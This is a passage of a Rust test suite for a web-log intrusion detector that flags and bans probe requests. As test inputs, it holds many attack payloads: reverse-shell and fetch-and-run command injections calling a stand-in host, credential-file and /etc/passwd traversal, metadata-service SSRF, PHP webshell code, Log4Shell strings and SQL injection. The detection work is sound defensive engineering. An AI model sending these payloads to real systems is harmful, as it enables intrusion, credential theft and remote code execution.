            metadata: {
                let mut m = HashMap::new();
                m.insert("path".to_string(), "/wp-login.php".to_string());
                m
            },
        };
        assert!(det.process(&event).is_none());
    }

    // --- 2026-10 hardening: segment / query / exact matching ---

    fn hit(det: &PathProbeDetector, path: &str) -> Option<DetectionSignal> {
        det.process(&make_http_event("100.64.0.9", path, EventType::Http4xx))
    }

    #[test]
    fn segment_paths_match_anywhere_on_boundaries() {
        let det = PathProbeDetector::new();
        for p in [
            "/kontakt/.git/config",
            "/.git/HEAD",
            "/app/.env",
            "/app/.env.bak",
            "/static/.DS_Store",
            "/old/.svn/entries",
            "/x/.aws/credentials",
            "/lib/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/a/%2egit/config",
            "/.git-credentials",
        ] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert_eq!(s.detector_name, "path_probe");
        }
        for p in [
            "/.github/workflows",
            "/blog/.gitignore-tips",
            "/docs/.environment",
            "/environment/.envelope",
            "/vendor/phpunits-guide",
            "/wiadomosci/2026/git-i-svn",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn query_patterns_catch_encoded_traversal_and_exploits() {
        let det = PathProbeDetector::new();
        for p in [
            "/index.php?lang=../../../../../../../../usr/local/lib/php/pearcmd&+config-create+/",
            "/?pagename=templates%252f%252e%252e%252f%252e%252e%252fusr/lib/php/peclcmd",
            "/cgi-bin/php-cgi?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
            "/page?file=..%2f..%2fetc%2fpasswd",
            "/page?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
            "/dl?f=../../windows/WIN.INI",
            "/search?q=${jndi:ldap://x.example/a}",
            "/x?q=%24%7Bjndi%3Aldap%3A%2F%2Fx%7D",
        ] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(s.reason.contains("query pattern"), "{p}: {}", s.reason);
        }
        for p in [
            "/search?q=folk+music+history",
            "/cgi-bin/koha/opac-search.pl?q=kw:passwords&sort_by=relevance",
            "/wp-json/batch/v1",
            "/?s=windows+ini+files",
            "/page?ref=../index.html",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn exact_paths_only_match_exactly() {
        let det = PathProbeDetector::new();
        for p in ["/mcp", "/mcp/", "/MCP", "/api/mcp", "/v1/models", "/v1/models?x=1"] {
            assert!(hit(&det, p).is_some(), "{p} must match");
        }
        for p in [
            "/mcp-news",
            "/blog/mcp",
            "/mcp/tools/list",
            "/llms.txt",
            "/v1/models/extra",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
        // Discovery endpoints score as reconnaissance, they do not ban alone.
        for p in ["/.well-known/mcp", "/sse"] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must score"));
            assert_eq!(s.severity, SOFT_SEVERITY, "{p}");
        }
    }

    #[test]
    fn artex_control_request_is_an_exact_path() {
        let det = PathProbeDetector::new();
        for p in [
            "/zzz-nonexistent-xyz123",
            "/zzz-nonexistent-xyz123/",
            "/ZZZ-Nonexistent-XYZ123",
            "//zzz-nonexistent-xyz123?x=1",
        ] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(s.reason.contains("exact path"), "{}", s.reason);
            assert_eq!(s.suggested_action, Action::Ban(Duration::from_secs(259_200)));
        }
        // The suffix changes from run to run: the stem is what counts.
        for p in ["/zzz-nonexistent-xyz1234", "/blog/zzz-nonexistent-xyz123"] {
            let s = hit(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(s.reason.contains("control request"), "{}", s.reason);
        }
        // A control request nobody's tool owns is reconnaissance, not a ban.
        let s = hit(&det, "/zzz/nonexistent").expect("scored");
        assert_eq!(s.severity, SOFT_SEVERITY);
    }

    #[test]
    fn legacy_with_config_is_prefix_only() {
        let det = PathProbeDetector::with_config(vec!["/secret".into()], Duration::from_secs(60));
        assert!(hit(&det, "/kontakt/.git/config").is_none());
        assert!(hit(&det, "/mcp").is_none());
        assert!(hit(&det, "/x?f=/etc/passwd").is_none());
    }

    #[test]
    fn ipv6_prefix_widens_ban_subject() {
        let det = PathProbeDetector::new();
        let ev = make_http_event("2001:db8:1:2::77", "/.env", EventType::Http4xx);
        assert_eq!(det.process(&ev).unwrap().source_ip.prefix_len(), 128);
        let det = PathProbeDetector::new().with_ipv6_prefix(64);
        assert_eq!(det.process(&ev).unwrap().source_ip.to_string(), "2001:db8:1:2::/64");
    }

    // --- 2026-10-22 production review: normalisation, new defaults ---

    fn kind_of(det: &PathProbeDetector, path: &str) -> Option<String> {
        hit(det, path).map(|s| s.reason)
    }

    #[test]
    fn rewritten_prefix_paths_still_match() {
        // nginx merges slashes and decodes before routing, WordPress serves
        // all of these as /xmlrpc.php.
        let det = PathProbeDetector::new();
        for p in [
            "//xmlrpc.php",
            "/%78mlrpc.php",
            "/./xmlrpc.php",
            "///wp-login.php?action=lostpassword",
            "/wp-includes/../xmlrpc.php",
            "http://node-a.example.org/xmlrpc.php",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("suspicious path"), "{p}: {r}");
        }
        // The raw target is still checked too: legacy configured prefixes
        // with encodings keep working.
        let det =
            PathProbeDetector::with_config(vec!["/cgi-bin/.%2e".into()], Duration::from_secs(60));
        assert!(hit(&det, "/cgi-bin/.%2e/.%2e/bin/sh").is_some());
    }

    #[test]
    fn credential_file_probes_are_caught_in_every_encoding() {
        let det = PathProbeDetector::new();
        for p in [
            "/.claude/.credentials.json",
            "/.claude/settings.json",
            "/.claude/settings.local.json",
            "/../.claude/.credentials.json",
            "/../../.claude/settings.json",
            "/%2e%2e%2f.claude%2f.credentials.json",
            "/..%2f.claude%2f.credentials.json",
            "/%2e%2e%2f%2e%2e%2fhome%2fadmin%2f.claude%2f.credentials.json",
            "/%252e%252e%252f.claude%252f.credentials.json",
            "/.docker/config.json",
            "/.npmrc",
            "/.aws/credentials",
            "/.netrc",
            "/%2egitconfig",
            "/%2eenv",
            "/.%65%6e%76.%70%72%6f%64%75%63%74%69%6f%6e",
            "/@fs/etc/passwd?raw??",
            "/@fs/C:/Windows/win.ini",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(
                r.contains("path segment") || r.contains("suspicious path"),
                "{p}: {r}"
            );
        }
        for p in [
            "/.dockerignore-guide",
            "/blog/claude-code-tips",
            "/fs/etc",
            "/npmrc-explained",
            "/@font/x.woff",
        ] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
    }

    #[test]
    fn traversal_above_root_is_caught() {
        let det = PathProbeDetector::new();
        for p in [
            "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
            "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/sh",
            "/icons/../../../../etc/hosts",
            "/static/%252e%252e/%252e%252e/%252e%252e/x",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("traversal") || r.contains("pattern"), "{p}: {r}");
        }
        for p in ["/a/b/../c", "/kontakt/./index.html", "/x/..", "/a/..b/c"] {
            assert!(hit(&det, p).is_none(), "{p} must not match");
        }
        let off = PathProbeDetector::new().with_traversal_detection(false);
        assert!(hit(&off, "/icons/../../../../srv/x").is_none());
    }

    #[test]
    fn attack_patterns_are_also_looked_for_in_the_path() {
        let det = PathProbeDetector::new();
        for p in [
            "/index.php/union%20all%20select%20null",
            "/download/..%2fetc/hosts",
            "/search/%3Cscript%3Ealert(1)%3C%2Fscript%3E",
            "/x/%24%7Bjndi:ldap://h.example/a%7D",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("query pattern"), "{p}: {r}");
        }
    }

    #[test]
    fn sqli_and_xss_payloads_in_query_are_caught() {
        let det = PathProbeDetector::new();
        for p in [
            // sqlmap against layered navigation (2026-10-22 review).
            "/odziez.html?cat=5%27%20UNION%20ALL%20SELECT%20%27qkvjq%27%2CNULL--%20-",
            "/odziez.html?price=1%20AND%20EXTRACTVALUE(5216%2CCONCAT(0x5c%2C0x71%2C(SELECT%20(ELT(5216%3D5216%2C1)))))",
            "/nawigacja.html?p=1)+UNION+ALL+SELECT+NULL,NULL,NULL--+-",
            "/biwak/uzdatnianie-wody.html?producent=12%22%20AND%20UPDATEXML(1%2CCONCAT(0x2e%2C0x7e)%2C1)--%20x",
            "/items/browse?collection=1/**/UNION/**/SELECT/**/NULL--",
            "/items/browse?sort_field=1%2F*%2A%2Funion%2F**%2Fselect%2F**%2F1,2,3",
            "/node?id=1%20AND%20SLEEP(5)",
            "/node?id=1;WAITFOR%20DELAY%20%270:0:5%27--",
            "/node?id=1%27%20or%20%271%27=%271",
            "/node?id=1'+OR+1=1--",
            "/node?q=1+union+select+0x7171,2",
            "/x?id=1%2527%2520union%2520all%2520select%2520null",
            "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
            "/search?q=%3CScRiPt%20src%3D//x.example/a.js%3E",
            "/x?id=(SELECT%20table_name%20FROM%20information_schema.tables)",
        ] {
            let r = kind_of(&det, p).unwrap_or_else(|| panic!("{p} must match"));
            assert!(r.contains("query pattern"), "{p}: {r}");
        }
    }

    #[test]
    fn plain_search_words_are_not_sqli() {
        let det = PathProbeDetector::new();
        for p in [
            "/catalogsearch/result/?q=select+union+jacket",
            "/catalogsearch/result/?q=kurtka+select",
            "/catalogsearch/result/index/?q=union+select",
            "/cgi-bin/koha/opac-search.pl?q=european+union+select+committee",
            "/cgi-bin/koha/opac-search.pl?idx=kw&q=union%20select%20committee%20report",
            "/search/node?keys=select+from+where",
            "/items/browse?search=sleep+deprivation&sort_field=added",
            "/items/browse?search=deep+sleep+(2010)",
            "/catalogsearch/result/?q=techy2cegcp7+or+23+pg_sleep+15",
            "/catalogsearch/result/?q=benchmark+2024",
            "/catalogsearch/result/?q=script+writing",
            "/blog/order-by-date/?orderby=date&order=desc",
            "/?s=information+schema",
        ] {
            assert!(
                hit(&det, p).is_none(),
                "{p} must not match: {:?}",
                kind_of(&det, p)
            );
        }
    }

    #[test]
    fn sqlmap_scan_is_banned_by_the_second_request() {
        // ~50 requests in 2 min, all 200: the first is a baseline, the
        // second already carries a payload. One path_probe signal scores
        // 200 × 0.95 = 190 ≥ the default ban threshold of 100.
        let det = PathProbeDetector::new();
        let mk = |p: &str| {
            let mut e = make_http_event("100.64.7.7", p, EventType::HttpRequest);
            e.metadata.insert("status_code".into(), "200".into());
            e
        };
        assert!(det.process(&mk("/odziez.html?cat=5")).is_none());
        let s = det
            .process(&mk(
                "/odziez.html?cat=5%20ORDER%20BY%201--%20-%20UNION%20ALL%20SELECT%20NULL--%20-",
            ))
            .expect("second request must signal");
        assert!(f32::from(s.severity) * s.confidence >= 100.0);
        // Immediate but short: a query-pattern hit bans for 6 h, not 72 h.
        assert_eq!(
            s.suggested_action,
            Action::Ban(Duration::from_secs(DEFAULT_QUERY_BAN_SECS))
        );
    }

    #[test]
    fn query_pattern_ban_is_shorter_than_path_ban() {
        let det = PathProbeDetector::new();
        let ban = |p: &str| {
            det.process(&make_http_event("100.64.7.8", p, EventType::HttpRequest))
                .unwrap_or_else(|| panic!("{p} must signal"))
                .suggested_action
        };
        let short = Action::Ban(Duration::from_secs(21_600));
        let long = Action::Ban(Duration::from_secs(259_200));
        // A crawler following a URL planted by an attacker: one hit, 6 h.
        assert_eq!(
            ban("/catalogsearch/result/?q=1%27%20AND%20UPDATEXML(1%2CCONCAT(0x7e%2CVERSION())%2C1)--"),
            short
        );
        assert_eq!(ban("/search?q=%3Cscript%3Ealert(1)%3C/script%3E"), short);
        assert_eq!(
            ban("/index.php?lang=../../usr/local/lib/php/pearcmd"),
            short
        );
        // Probe paths, segments, exact paths and traversal keep 72 h.
        for p in [
            "/wp-login.php",
            "/kontakt/.git/config",
            "/mcp",
            "/icons/../../etc/hosts",
        ] {
            assert_eq!(ban(p), long, "{p}");
        }
        // A path pattern wins over a query pattern in the same request.
        assert_eq!(ban("/.env?id=1%20AND%20SLEEP(5)"), long);

        // with_config keeps one duration for everything unless overridden.
        let det = PathProbeDetector::with_config(vec!["/x".into()], Duration::from_secs(7200))
            .with_extended_matching(vec![], vec!["jndi:".into()], vec![]);
        let e = make_http_event("100.64.7.9", "/?q=${jndi:x}", EventType::HttpRequest);
        assert_eq!(
            det.process(&e).unwrap().suggested_action,
            Action::Ban(Duration::from_secs(7200))
        );
        let det = det.with_query_ban_duration(Duration::from_secs(600));
        assert_eq!(
            det.process(&e).unwrap().suggested_action,
            Action::Ban(Duration::from_secs(600))
        );
    }

    #[test]
    fn percent_decode_handles_edge_cases() {
        assert_eq!(percent_decode("%2e%2E%2f"), "../");
        assert_eq!(percent_decode("%"), "%");
        assert_eq!(percent_decode("%zz%4"), "%zz%4");
        assert_eq!(percent_decode("a%252fb"), "a%2fb");
        // Multi-byte input must not panic.
        let det = PathProbeDetector::new();
        assert!(hit(&det, "/zażółć/gęślą?q=jaźń").is_none());
    }

    // --- 2026-11-27: targeted-exploitation patterns ---

    fn ev(path: &str) -> NormalizedEvent {
        let mut metadata = std::collections::HashMap::new();
        metadata.insert("path".to_string(), path.to_string());
        NormalizedEvent {
            timestamp: chrono::Utc::now(),
            source_ip: "100.64.7.7".parse().unwrap(),
            event_type: EventType::HttpRequest,
            source_name: "nginx".into(),
            raw_line: String::new(),
            metadata,
        }
    }

    #[test]
    fn targeted_payloads_are_flagged() {
        let d = PathProbeDetector::new();
        for p in [
            "/download.php?f=..%2f..%2fwp-config.php",
            "/download.php?f=%252e%252e%252f%252e%252e%252fconfig",
            "/view?file=..%5C..%5Cboot",
            "/page?name={{7*7}}",
            "/page?name=%24%7B7*7%7D",
            "/x?t={{''.__class__.__mro__}}",
            "/ping?host=127.0.0.1;bash+-i+>%26+/dev/tcp/100.64.0.1/4444",
            "/ping?host=1%7Cwget+http://100.64.0.1/a.sh",
            "/ping?host=$(curl%20http://100.64.0.1/a)",
            "/fetch?url=http://169.254.169.254/latest/meta-data/",
            "/fetch?url=gopher://127.0.0.1:6379/_x",
            "/?x=${${::-j}${::-n}${::-d}${::-i}:${lower:l}dap://h/a}",
            "/?x=%24%7Benv%3AAWS_SECRET%7D",
            "/index.php?c=%3C%3Fphp+system($_GET[1])%3B",
            "/index.php?id=1+UNION%23foo%0ASELECT+NULL,NULL",
            "/index.php?id=1'+UNION--+x%0AALL+SELECT+1",
            "/photo/23?lang=pl'+ORDER+BY+1--+-",
            "/photo/23?lang=pl%27%20ORDER%20BY%201000--%20-",
            r"/s?q=x\x22 or \x221\x22=\x221",
            "/composer.json",
            "/package.json?v=1",
            "/server-status/",
            "/.vscode/sftp.json",
            "/wp-content/uploads/2026/11/x.php",
            "/wp-content/uploads/a.PHP?cmd=id",
            "/wp-content/uploads/shell.phtml/extra",
            "/sklep/pub/media/tmp/s.php",
            "/sites/default/files/x.php5",
            "/media/custom_options/quote/a/b/123index.php",
            "/paypal/transparent/response/?<?=eval(base64_decode($_GET[0]))?>&r=1_2",
            "/paypal/transparent/response/?%3C%3F%3Deval($_GET[0])%3F%3E",
        ] {
            assert!(d.process(&ev(p)).is_some(), "{p}");
        }
    }

    #[test]
    fn ordinary_requests_stay_clean() {
        let d = PathProbeDetector::new();
        for p in [
            "/",
            "/cgi-bin/koha/opac-search.pl?q=ccl%3Dsu%3A%22Museums%22&sort_by=relevance_dsc",
            "/cgi-bin/koha/opac-search.pl?q=curl+i+http+w+praktyce",
            "/cgi-bin/koha/opac-search.pl?q=order+by+10+monks",
            "/catalogsearch/result/?q=bash+-+przewodnik",
            "/?s=c%23+i+c%2B%2B",
            "/app/package.json",
            "/docs/composer.json",
            "/wp-content/uploads/2026/11/photo.jpg",
            "/wp-content/uploads/php-logo.png",
            "/wp-content/plugins/x/y.php",
            "/pub/media/catalog/product/a/b/ab.php.jpg",
            "/img.php?src=../img/a.png",
            "/wp-json/wp/v2/users/me",
        ] {
            assert!(d.process(&ev(p)).is_none(), "{p}");
        }
    }

    // --- 2026-11-28: base64, referer, soft tier, payload wave ---

    fn ev_full(ip: &str, path: &str, referer: Option<&str>, ts: chrono::DateTime<chrono::Utc>) -> NormalizedEvent {
        let mut e = ev(path);
        e.source_ip = ip.parse().unwrap();
        e.timestamp = ts;
        if let Some(r) = referer {
            e.metadata.insert("referer".to_string(), r.to_string());
        }
        e
    }

    #[test]
    fn base64_payloads_are_decoded_and_matched() {
        let d = PathProbeDetector::new();
        for p in [
            "/?p=179&a=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZCUwMA==&act=x",
            "/index.php?file=data:text/plain;base64,PD9waHAgc3lzdGVtKCd3aG9hbWknKTs/Pg==",
            // `' UNION ALL SELECT NULL--` in base64url
            "/api?q=JyBVTklPTiBBTEwgU0VMRUNUIE5VTEwtLQ",
        ] {
            let s = d.process(&ev(p)).unwrap_or_else(|| panic!("{p}"));
            assert!(s.reason.contains("base64 payload") || s.reason.contains("query pattern"), "{p}: {}", s.reason);
        }
        // Ordinary base64 is never a hit by itself.
        for p in [
            "/?_gl=1*18v5x5l*_ga*MTIzNDU2Nzg5LjE3MDAwMDAwMDA.*_ga_EXAMPLE0000*czE3MDAwMDAwMDAkbzEkZzEkdDE3MDAwMDAwOTMkajYwJGwwJGgw",
            "/checkout/cart/add/uenc/aHR0cHM6Ly9zaG9wLmV4YW1wbGUub3JnL3Byb2R1Y3QuaHRtbA,,/product/7/",
            "/oauth/callback?state=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4ifQ.sig",
        ] {
            assert!(d.process(&ev(p)).is_none(), "{p}");
        }
        let off = PathProbeDetector::new().with_base64_inspection(false);
        assert!(off.process(&ev("/?a=Li4vLi4vLi4vLi4vZXRjL3Bhc3N3ZCUwMA==")).is_none());
    }

    #[test]
    fn tool_referers_are_checked_browser_referers_are_not() {
        let d = PathProbeDetector::new();
        let now = chrono::Utc::now();
        for r in ["${jndi:ldap://100.64.0.1/a}", "'\"><script>alert(1)</script>", "1' AND (SELECT 1 FROM x)-- "] {
            let s = d.process(&ev_full("100.64.9.1", "/", Some(r), now)).unwrap_or_else(|| panic!("{r}"));
            assert!(s.reason.contains("referer payload"), "{}", s.reason);
        }
        // A real browser URL is never inspected (a third-party page must
        // not be able to get its visitors banned).
        for r in [
            "https://evil.example/?x=${jndi:ldap://h/a}",
            "http://search.example/?q=union+all+select",
            "android-app://com.google.android.gm/",
        ] {
            assert!(d.process(&ev_full("100.64.9.1", "/", Some(r), now)).is_none(), "{r}");
        }
    }

    #[test]
    fn soft_recon_adds_up_to_a_ban_only_with_distinct_paths() {
        let d = PathProbeDetector::new();
        let now = chrono::Utc::now();
        let w = |s: &DetectionSignal| (s.severity as f32 * s.confidence) as u32;
        // Same soft path repeated: one signal.
        let first = d.process(&ev_full("100.64.8.1", "/readme.html", None, now)).unwrap();
        assert_eq!(w(&first), 36);
        assert!(first.reason.contains("reconnaissance"));
        assert!(d.process(&ev_full("100.64.8.1", "/readme.html", None, now)).is_none());
        // (The users listing counts when the site refuses it; served, it is
        // the block editor of someone logged in.)
        let mut listing = ev_full("100.64.8.1", "/?rest_route=/wp/v2/users&per_page=30", None, now);
        listing.metadata.insert("status_code".to_string(), "404".to_string());
        let a = d.process(&listing).unwrap();
        let b = d.process(&ev_full("100.64.8.1", "/openapi.json", None, now)).unwrap();
        assert!(w(&first) + w(&a) + w(&b) >= 100);
        // Anchored parameter names; one user page is one hit (36), far from
        // a ban, and each further id is another.
        assert!(d.process(&ev_full("100.64.8.2", "/?post_author=1", None, now)).is_none());
        let refused = |path: &str| {
            let mut e = ev_full("100.64.8.2", path, None, now);
            e.metadata.insert("status_code".to_string(), "404".to_string());
            e
        };
        let one = d.process(&refused("/wp-json/wp/v2/users/1")).unwrap();
        assert_eq!(w(&one), 36);
        assert!(d.process(&refused("/wp-json/wp/v2/users/1")).is_none());
        assert!(d.process(&refused("/?author=2")).is_some());
        // A hit counts again once its signal has left the window.
        let later = now + chrono::Duration::seconds(DEFAULT_SOFT_WINDOW_SECS as i64 + 1);
        assert!(d.process(&ev_full("100.64.8.1", "/readme.html", None, later)).is_some());
    }

    #[test]
    fn payload_hits_feed_the_wave() {
        use crate::detectors::payload_wave::{PayloadWave, PayloadWaveConfig};
        let dir = tempfile::tempdir().unwrap();
        let flag = dir.path().join("wave");
        let d = PathProbeDetector::new().with_payload_wave(Some(PayloadWave::new(PayloadWaveConfig {
            min_sources: 3,
            flag_file: Some(flag.clone()),
            ..Default::default()
        })));
        let now = chrono::Utc::now();
        for i in 1..=3 {
            let p = "/photo/23?lang=pl%27%20ORDER%20BY%201--%20-";
            assert!(d.process(&ev_full(&format!("100.64.{i}.5"), p, None, now)).is_some());
        }
        assert!(flag.exists());
        // Soft recon and plain probes do not count as payloads.
        let d2 = PathProbeDetector::new().with_payload_wave(Some(PayloadWave::new(PayloadWaveConfig {
            min_sources: 2,
            flag_file: Some(dir.path().join("wave2")),
            ..Default::default()
        })));
        d2.process(&ev_full("100.64.1.5", "/readme.html", None, now));
        d2.process(&ev_full("100.64.2.5", "/.env", None, now));
        assert!(!dir.path().join("wave2").exists());
    }

    fn req(path: &str, method: &str, status: u16) -> NormalizedEvent {
        let mut e = make_http_event("100.64.0.7", path, EventType::Http4xx);
        e.metadata.insert("method".into(), method.into());
        e.metadata.insert("status_code".into(), status.to_string());
        e
    }

    #[test]
    fn agent_control_requests_and_markers_ban_at_once() {
        let det = PathProbeDetector::new();
        for path in [
            "/zzz-nonexistent-404",
            "/zzz-nonexistent-probe-12345.txt",
            "/api/zzz_nonexistent_abc.txt",
            "/Notexist-xyz",
            "/nonexistent-path-298770924.php",
            "/uploads/artx_1a2b3c4d.php",
            "/artex-canary-k3j2h1g0",
            "/zzartx123.php",
            "/search?q=1&f=/tmp/artex/o.txt",
            "/.mcp.json",
            "/.cursor/mcp.json",
            "/.claude/settings.json",
            "/api/v1/renewal-queue",
            "/api/yield-api",
            "/api/tags",
            "/xmlrpc",
            "/.bzr/branch/branch.conf",
        ] {
            let s = hit(&det, path).unwrap_or_else(|| panic!("no signal for {path}"));
            assert_eq!(s.severity, 200, "{path}");
        }
        for path in [
            "/sklep/smartex-farba-10l",
            "/katalog/cartex",
            "/artex-farba-biala-10l.html",
            "/catalogsearch/result/?q=artex",
            "/artexpo-2026/program",
            "/ssearch",
            "/llms.txt",
            "/xmlrpcs",
            "/blog/ship-order-status",
            "/media/catalog/product/k/a/kartex_outlet_1.jpg",
            "/?utm_campaign=smartex_outdoor_2027",
            "/cgi-bin/koha/opac-search.pl?q=artx",
            "/catalogsearch/result/?q=ARTX+2000",
            "/interact.shtml",
            "/szukaj?q=co+to+jest+webhook.site",
            "/szukaj?q=czekaj....//",
            "/.well-known/resource-that-should-not-exist-whose-status-code-should-not-be-200/",
        ] {
            assert!(hit(&det, path).is_none(), "{path}");
        }
        // The staging directory of a documented intrusion, other frameworks'
        // control requests and canaries.
        for path in [
            "/zz9911b/c.php",
            "/this-path-does-not-exist-raptor-probe",
            "/nrsplt_baseline_404_check_9x7",
            "/bs-nonexistent-k3j2h1",
            "/callback?code=AAAA&state=notvalidb64!!",
            "/p?t=eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.e30.",
            "/shell.php?k=x9f3c2b7e&c=id",
            "/search?q=hexstrikeXSSTest123",
            "/?rdmncb=1",
        ] {
            let s = hit(&det, path).unwrap_or_else(|| panic!("no signal for {path}"));
            assert_eq!(s.severity, 200, "{path}");
        }
        // Generic "missing page" words: one scored hit, however many variants.
        let det = PathProbeDetector::new();
        let a = det.process(&req("/a/nonexistent", "GET", 404)).expect("scored");
        assert_eq!(a.severity, SOFT_SEVERITY);
        assert!(det.process(&req("/this-page-does-not-exist-41", "GET", 404)).is_none());
        // ...and nothing when the site serves a page of that name.
        let det = PathProbeDetector::new();
        assert!(det.process(&req("/blog/the-nonexistent-knight", "GET", 200)).is_none());
    }

    #[test]
    fn paths_an_application_may_serve_are_probes_only_when_refused() {
        for path in ["/api/tags", "/v1/chat/completions", "/jsonrpc", "/xmlrpc", "/ship-order", "/api/yield-api"] {
            let det = PathProbeDetector::new();
            // Served, revalidated, redirected (to https, to a trailing
            // slash), rate-limited or hung up on: not a refusal.
            for status in [200, 204, 304, 301, 302, 429, 499, 500] {
                assert!(det.process(&req(path, "GET", status)).is_none(), "{path} {status}");
            }
            for status in [404, 403, 444] {
                let det = PathProbeDetector::new();
                let s = det.process(&req(path, "GET", status)).unwrap_or_else(|| panic!("{path} {status}"));
                assert_eq!(s.severity, 200, "{path}");
            }
        }
        // A served name does not hide what else is in the request.
        let det = PathProbeDetector::new();
        for target in [
            "/index.php/ship-order?file=../../../../etc/passwd",
            "/ship-order/.env",
            "/ship-order/.git/config",
            "/api/tags?x=${jndi:ldap://x.oast.fun/a}",
            "/xmlrpc?cmd=cat+/etc/passwd",
            "/yield-api/wp-content/uploads/x.php",
            "/cgi-bin/koha/opac-search.pl/ship-order?q=1'+union+select+load_file('/etc/passwd')",
        ] {
            let s = det.process(&req(target, "GET", 200)).unwrap_or_else(|| panic!("no signal for {target}"));
            assert_eq!(s.severity, 200, "{target}");
            assert!(!s.reason.contains("wordlist word"), "{}", s.reason);
        }
        // A listed probe path stays one whatever the answer.
        let det = PathProbeDetector::new();
        assert!(det.process(&req("/.mcp.json", "GET", 200)).is_some());
    }

    #[test]
    fn new_payload_patterns() {
        let det = PathProbeDetector::new();
        for path in [
            "/p?u=http://abc123.oast.fun/x",
            "/p?cb=https://webhook.site/3f1c",
            "/p?id=1;EXEC+xp_cmdshell+'id'",
            "/p?id=1+union+select+1+into+outfile+'/var/www/x.php'",
            "/p?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.e30.",
            "/p?f=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/hosts",
            "/app/..;/manager/html",
            "/p?page=/tmp/sess_abcdef0123456789",
        ] {
            assert!(hit(&det, path).is_some(), "{path}");
        }
        // A catalogue search in plain words is not a payload.
        assert!(hit(&det, "/cgi-bin/koha/opac-search.pl?q=report+from+program+committee").is_none());
        assert!(hit(&det, "/upload_file.php").is_none());
    }

    #[test]
    fn connect_and_foreign_absolute_targets_are_proxy_probes() {
        let det = PathProbeDetector::new();
        let s = det.process(&req("ip.cypher.rest:443", "CONNECT", 400)).expect("CONNECT");
        assert!(s.reason.contains("open-proxy probe"), "{}", s.reason);
        assert_eq!(s.severity, 200);
        let s = det.process(&req("http://httpbin.org/get", "GET", 400)).expect("judge host");
        assert!(s.reason.contains("httpbin.org"), "{}", s.reason);
        assert!(det.process(&req("icap://icap-server.example/server?arg=87", "GET", 400)).is_some());
        // The parser's origin-form path plus its target_host metadata.
        let mut e = req("/get", "GET", 400);
        e.metadata.insert("target_host".into(), "httpbin.org".into());
        assert!(det.process(&e).is_some());
    }

    #[test]
    fn absolute_form_for_the_site_itself_is_matched_as_its_path() {
        let det = PathProbeDetector::new();
        // Served or redirected: an ordinary request written in absolute form.
        assert!(det.process(&req("http://shop.example.org/?p=1337", "GET", 301)).is_none());
        assert!(det.process(&req("http://shop.example.org/kontakt", "GET", 200)).is_none());
        // The same form does not hide a probe path.
        let s = det.process(&req("http://shop.example.org/wp-login.php", "GET", 200)).expect("prefix path");
        assert!(s.reason.contains("/wp-login.php"), "{}", s.reason);
        assert!(det.process(&req("http://shop.example.org/mcp", "GET", 404)).is_some());
    }

    #[test]
    fn unserved_absolute_targets_for_other_hosts_score_once() {
        let det = PathProbeDetector::new();
        let a = det.process(&req("http://one.example.net/", "GET", 400)).expect("first");
        assert_eq!(a.severity, SOFT_SEVERITY);
        assert!(a.reason.contains("one.example.net"), "{}", a.reason);
        // More host names add nothing: `www.` and the bare name of the site
        // itself would otherwise add up.
        assert!(det.process(&req("http://one.example.net/again", "GET", 404)).is_none());
        assert!(det.process(&req("http://two.example.net/", "GET", 400)).is_none());
        assert!(det.process(&req("http://www.two.example.net/favicon.ico", "GET", 404)).is_none());
        // A dropped connection (444) is a refusal too.
        let det = PathProbeDetector::new();
        assert!(det.process(&req("http://ip-check.example.net/ip", "GET", 444)).is_some());
        // Served or redirected: indistinguishable from the site's own name.
        let det = PathProbeDetector::new();
        assert!(det.process(&req("http://shop.example.org/", "GET", 301)).is_none());
    }

    #[test]
    fn wordpress_account_enumeration_counts_per_value() {
        let det = PathProbeDetector::new();
        let a = det.process(&req("/?author=1", "GET", 301)).expect("author=1");
        assert_eq!(a.severity, SOFT_SEVERITY);
        assert!(det.process(&req("/?author=1", "GET", 301)).is_none(), "repeat");
        assert!(det.process(&req("/?author=2", "GET", 301)).is_some());
        let c = det.process(&req("/?author=3", "GET", 404)).expect("author=3");
        assert!(c.reason.contains("3 distinct"), "{}", c.reason);

        let det = PathProbeDetector::new();
        assert!(det.process(&req("/wp-json/wp/v2/users/1", "GET", 401)).is_some());
        assert!(det.process(&req("/wp-json/wp/v2/users/2", "GET", 404)).is_some());
        assert!(det.process(&req("/index.php?rest_route=/wp/v2/users/3", "GET", 401)).is_some());
        assert!(det.process(&req("/index.php?rest_route=%2Fwp%2Fv2%2Fusers%2F3", "GET", 401)).is_none());

        let det = PathProbeDetector::new();
        assert!(det.process(&req("/wp-json/wp/v2/users?per_page=1&page=1", "GET", 401)).is_some());
        assert!(det.process(&req("/wp-json/wp/v2/users?per_page=1&page=2", "GET", 401)).is_some());
        assert!(det.process(&req("/wp-json/wp/v2/users?search=adm", "GET", 401)).is_some());
    }

    #[test]
    fn editors_and_admin_screens_are_not_enumeration() {
        let det = PathProbeDetector::new();
